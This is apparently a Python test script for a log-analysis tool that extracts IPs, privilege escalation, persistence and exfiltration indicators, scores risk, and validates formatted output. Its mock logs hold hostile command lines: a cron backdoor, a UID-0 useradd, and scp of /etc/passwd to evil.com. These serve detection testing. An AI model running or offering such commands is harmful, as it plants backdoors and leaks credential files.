import sys
import os

# Add the cyberwing directory to sys.path so we can import its modules
sys.path.append(os.path.abspath(os.path.join(os.path.dirname(__file__), 'cyberwing')))

from agent.layer_a_extractor import extract_all
from tools.risk_scorer import score_risk
from agent.layer_d_validator import parse_constraints, validate_output

def test_layer_a():
    print("--- TESTING LAYER A (Extraction) ---")
    mock_log = """
    2023-10-01 10:00:00 Failed password for root from 192.168.1.100 port 22 ssh2
    Connection from 10.0.0.51
    Command executed: user session opened for root uid=0
    Detected MITRE T1059.001
    Scheduled cron job added: * * * * * /tmp/backdoor.sh
    File exfiltration via scp /etc/passwd user@evil.com:/tmp
    """
    
    layer_a_findings = extract_all(mock_log)
    print("Extracted Data:", layer_a_findings)
    assert len(layer_a_findings["ips"]) == 2, "Expected 2 IPs"
    assert len(layer_a_findings["privilege_escalation"]) == 1, "Expected UID=0 creation"
    assert len(layer_a_findings["persistence"]) == 1, "Expected cron job"
    assert len(layer_a_findings["mitre_techniques"]) == 1, "Expected T1059.001"
    assert len(layer_a_findings["exfiltration"]) == 1, "Expected scp exfiltration"
    print("Layer A Passed!\n")

def test_layer_b():
    print("--- TESTING LAYER B (Risk Scoring) ---")
    mock_findings = {
        "privilege_escalation": ["useradd hacker -o -u 0 -g 0"], # +20
        "persistence": ["* * * * * /tmp/backdoor.sh"],           # +15
        "exfiltration": ["scp /etc/passwd user@evil.com:/tmp"],  # +25
        "ips": ["1.1.1.1", "2.2.2.2", "3.3.3.3", "4.4.4.4"]      # >3 IPs = +5
    }
    # Expected score = 20 + 15 + 25 + 5 = 65 (HIGH)
    
    risk_res = score_risk(mock_findings)
    print("Risk Score Result:", risk_res)
    assert risk_res["score"] == 65, f"Expected 65, got {risk_res['score']}"
    assert risk_res["severity"] == "HIGH", f"Expected HIGH, got {risk_res['severity']}"
    print("Layer B Passed!\n")

def test_layer_d():
    print("--- TESTING LAYER D (Validator) ---")
    prompt = "Give me 3 bullet points. Each point should have 5 words exactly."
    constraints = parse_constraints(prompt)
    print("Parsed Constraints:", constraints)
    
    valid_output = '''
    - This is point number one.
    - Here is the second point.
    - And finally the third point.
    '''
    
    invalid_output_1 = '''
    - This is point number one.
    - Here is the second point.
    ''' # Only 2 points
    
    invalid_output_2 = '''
    - This is point number one.
    - Here is the second point which is too long.
    - And finally the third point.
    ''' # Point 2 has 8 words
    
    is_valid, msg = validate_output(valid_output, constraints)
    assert is_valid, f"Expected valid, got invalid: {msg}"
    
    is_valid, msg = validate_output(invalid_output_1, constraints)
    assert not is_valid, "Expected invalid for 2 points"
    assert "Expected exactly 3 bullet points" in msg
    
    is_valid, msg = validate_output(invalid_output_2, constraints)
    assert not is_valid, "Expected invalid for word count"
    assert "Expected exactly 5 words" in msg
    
    print("Layer D Passed!\n")

if __name__ == "__main__":
    try:
        test_layer_a()
        test_layer_b()
        test_layer_d()
        print("ALL TESTS PASSED SUCCESSFULLY.")
    except Exception as e:
        print(f"TEST FAILED: {e}")
        sys.exit(1)
